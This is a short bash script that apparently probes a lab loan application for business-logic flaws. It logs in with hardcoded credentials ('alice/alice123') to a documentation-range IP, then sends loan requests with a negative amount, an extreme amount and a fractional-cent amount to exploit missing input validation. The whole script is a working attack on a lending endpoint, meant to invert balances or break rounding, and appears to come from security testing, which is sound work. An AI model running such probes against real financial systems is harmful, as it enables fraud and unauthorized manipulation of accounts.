#!/usr/bin/env bash
# Business-logic abuse of the loan request endpoint (source: "Vulnerability: No
# input validation on amount"). Tests negative amounts (potentially inverting a
# later balance credit), extreme values, and non-numeric/overflow-shaped input.
TARGET=${1:-192.0.2.141}
TOKEN=$(curl -s -X POST http://$TARGET:8083/login -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[LoanBusinessLogicAbuse] Requesting a negative-amount loan..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/request_loan" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"amount":-50000}' | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2

echo "[LoanBusinessLogicAbuse] Requesting an extreme-magnitude loan..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/request_loan" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"amount":999999999999}' | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2

echo "[LoanBusinessLogicAbuse] Requesting a fractional-cent loan (rounding probe)..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/request_loan" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"amount":0.0001}' | python3 -c "import sys,json; print(json.load(sys.stdin))" 2>/dev/null | head -2
